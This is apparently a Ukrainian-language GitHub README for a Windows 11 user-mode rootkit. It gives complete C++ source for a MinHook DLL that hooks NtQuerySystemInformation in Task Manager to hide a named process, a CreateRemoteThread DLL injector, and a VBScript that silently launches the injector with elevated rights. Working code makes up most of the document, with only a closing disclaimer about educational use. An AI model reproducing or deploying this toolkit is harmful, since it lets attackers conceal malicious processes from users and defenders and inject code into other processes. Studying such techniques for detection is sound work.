# 👻 Windows 11 User-Mode Rootkit (API Hooking)
![C++](https://img.shields.io/badge/C++-00599C?style=for-the-badge&logo=c%2B%2B&logoColor=white)
![Windows 11](https://img.shields.io/badge/Windows_11-0078D4?style=for-the-badge&logo=windows-11&logoColor=white)
![MinHook](https://img.shields.io/badge/MinHook-Hooking-red?style=for-the-badge)
![VBScript](https://img.shields.io/badge/VBScript-000000?style=for-the-badge&logo=windows&logoColor=white)
 

## 📖 Про проєкт
Цей проєкт демонструє створення класичного User-Mode Rootkit для приховування процесів у Диспетчері завдань Windows 11. Замість втручання в ядро (Ring 0), ми використовуємо техніку **API Hooking** (перехоплення функцій) за допомогою бібліотеки `MinHook`.

Ми змушуємо Диспетчер завдань завантажити нашу шкідливу (умовно) бібліотеку, яка перехоплює системний виклик `NtQuerySystemInformation`. Коли Диспетчер запитує список запущених процесів, наша DLL фільтрує відповідь і видаляє звідти цільовий процес (`lodar.exe`).

---

## 🏗️ Архітектура проєкту

Проєкт складається з трьох основних компонентів:

1. **`lodar.exe` (Target Process):** Спеціально скомпільований "тихий" Windows-додаток (без консолі), який висить у пам'яті і є нашою ціллю для приховування.
2. **`HideProcessDll.dll` (The Hook):** Бібліотека, яка впроваджується в `Taskmgr.exe`. Вона підміняє оригінальну функцію побудови списку процесів.
3. **`Injector.exe` + `run.hidden.vbs` (The Delivery):** Інструменти для непомітного підняття привілеїв (UAC) та виконання DLL Injection у системний процес Диспетчера завдань.

---

## 🚀 Демонстрація роботи (Крок за кроком)

### Крок 1: Запуск цільового процесу
Спочатку ми запускаємо `lodar.exe`. Оскільки це підсистема Windows, він відображається у списку як самостійний процес, а не ховається у групах терміналу.

[Запущений процес у Диспетчері завдань]
<img width="963" height="771" alt="Снимок экрана 2026-04-27 140747" src="https://github.com/user-attachments/assets/72d50805-805e-458b-b10b-3262594bdb4b" />


*(Тут видно, що `lodar.exe` присутній у вкладці "Програми")*

### Крок 2: Ін'єкція DLL
Запускаємо скрипт `run.hidden.vbs`. Він непомітно викликає `Injector.exe` з правами адміністратора та передає йому аргументи: в який процес впровадитись і яку DLL завантажити.

```vbscript
' Фрагмент коду запуску (VBScript)
Set UAC = CreateObject("Shell.Application")
UAC.ShellExecute "C:\Hook\Injector.exe", "Taskmgr.exe ""C:\Hook\HideProcessDll.dll""", "", "runas", 0

```
<img width="1031" height="768" alt="Снимок экрана 2026-04-27 141041" src="https://github.com/user-attachments/assets/ea266431-a917-4640-9cbc-4ee1886bb04a" />


### Код (HideProcessDll.cpp)
```C++
#include <windows.h>
#include <winternl.h>
#include "MinHook.h"

// Прототип функції
typedef NTSTATUS(NTAPI* pNtQuerySystemInformation)(
    SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);
pNtQuerySystemInformation OriginalNtQuerySystemInformation = nullptr;


#define HIDDEN_PROC_NAME L"lodar.exe" 

// Хук функції
NTSTATUS NTAPI MyNtQuerySystemInformation(
    SYSTEM_INFORMATION_CLASS SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength
) {
    NTSTATUS status = OriginalNtQuerySystemInformation(
        SystemInformationClass, SystemInformation, SystemInformationLength, ReturnLength);

    if (NT_SUCCESS(status) && SystemInformationClass == SystemProcessInformation) {
        auto* curr = (SYSTEM_PROCESS_INFORMATION*)SystemInformation;
        SYSTEM_PROCESS_INFORMATION* prev = nullptr;

        while (curr) {
            if (curr->ImageName.Buffer && _wcsicmp(curr->ImageName.Buffer, HIDDEN_PROC_NAME) == 0) {
                if (prev) {
                    // Вирізати зі списку
                    if (curr->NextEntryOffset)
                        prev->NextEntryOffset += curr->NextEntryOffset;
                    else
                        prev->NextEntryOffset = 0;
                }
                else {
                    if (curr->NextEntryOffset) {
                        auto* next = (SYSTEM_PROCESS_INFORMATION*)((BYTE*)curr + curr->NextEntryOffset);
                        size_t bytes = SystemInformationLength - ((ULONG)((BYTE*)next - (BYTE*)SystemInformation));
                        memmove(curr, next, bytes);
                        continue; // не пересувати prev
                    }
                    else {
                        memset(curr, 0, sizeof(SYSTEM_PROCESS_INFORMATION));
                        break;
                    }
                }
            }
            prev = curr;
            if (!curr->NextEntryOffset) break;
            curr = (SYSTEM_PROCESS_INFORMATION*)((BYTE*)curr + curr->NextEntryOffset);
        }
    }
    return status;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    if (ul_reason_for_call == DLL_PROCESS_ATTACH) {
        MH_Initialize();
        MH_CreateHookApi(L"ntdll", "NtQuerySystemInformation",
            &MyNtQuerySystemInformation, (LPVOID*)&OriginalNtQuerySystemInformation);
        MH_EnableHook(MH_ALL_HOOKS);
    }
    else if (ul_reason_for_call == DLL_PROCESS_DETACH) {
        MH_Uninitialize();
    }
    return TRUE;
}
```

### Код (Injector.cpp)
```C++
#include <windows.h>
#include <tlhelp32.h>
#include <string>
#include <iostream>

// Функція для пошуку процесу 
DWORD GetProcId(const char* procName) {
    DWORD pid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    // Конвертуємо текст для сумісності з Unicode-налаштуваннями Visual Studio
    std::string narrowName(procName);
    std::wstring wideName(narrowName.begin(), narrowName.end());

    PROCESSENTRY32W pe = { sizeof(pe) };
    if (Process32FirstW(snap, &pe)) {
        do {
            if (!_wcsicmp(pe.szExeFile, wideName.c_str())) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

// Функція інжекції (впровадження DLL)
bool Inject(DWORD pid, const char* dllPath) {
    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProc) return false;

    // Виділяємо пам'ять у чужому процесі
    void* mem = VirtualAllocEx(hProc, nullptr, strlen(dllPath) + 1, MEM_COMMIT, PAGE_READWRITE);
    if (!mem) {
        CloseHandle(hProc);
        return false;
    }

    // Записуємо шлях до нашої DLL
    WriteProcessMemory(hProc, mem, dllPath, strlen(dllPath) + 1, nullptr);

    // Примусово запускаємо потік, який завантажить DLL
    HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
        (LPTHREAD_START_ROUTINE)LoadLibraryA, mem, 0, NULL);

    if (!hThread) {
        VirtualFreeEx(hProc, mem, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return false;
    }

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    CloseHandle(hProc);
    return true;
}

int main(int argc, char* argv[]) {
    // Перевіряємо, чи передали нам потрібні аргументи
    if (argc != 3) {
        std::cout << "Usage: Injector.exe <ProcessName.exe> <PathToDll>\n";
        return 1;
    }

    // Шукаємо PID Диспетчера задач
    DWORD pid = GetProcId(argv[1]);
    if (!pid) {
        std::cout << "Process not found!\n";
        return 1;
    }

    // Виконуємо інжекцію
    if (Inject(pid, argv[2])) {
        std::cout << "DLL injected successfully!\n";
    }
    else {
        std::cout << "Inject FAILED!\n";
    }

    return 0;
}
```
### Код (lodar.cpp)
```C++
#include <windows.h>


int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    
    MessageBoxA(NULL, "Я тут", "Lodar Target", MB_OK | MB_ICONINFORMATION);

    return 0;
}
```

### Ключові досягнення та реалізований функціонал:

**API Hooking:** Виконано перехоплення недокументованої системної функції NtQuerySystemInformation (рівень ntdll.dll) за допомогою бібліотеки MinHook.

**Маніпуляція пам'яттю (MitM):** Реалізовано алгоритм перехоплення та редагування зв'язного списку структур SYSTEM_PROCESS_INFORMATION у пам'яті Диспетчера завдань у реальному часі.

**Безпека роботи з вказівниками:** Застосовано хірургічне зміщення пам'яті (memmove) для запобігання крашам системи при видаленні цільового процесу з початку списку.

**DLL Injection:** Розроблено C++ інжектор (CreateRemoteThread, WriteProcessMemory) для впровадження фільтруючої бібліотеки в чужий адресний простір (Taskmgr.exe).

**Автоматизація запуску:** Написано VBScript для ініціалізації процесу ін'єкції з автоматичним запитом прав адміністратора (UAC).


## ⚠️ Відмова від відповідальності 
Цей програмний код надаю виключно в **освітніх та дослідницьких цілях**. 
Я, як автор не несу жодної відповідальності за будь-яке пряме чи непряме використання цього коду іншими особами. Наголошую на використанні тільки на своїх віртуальних машинах.
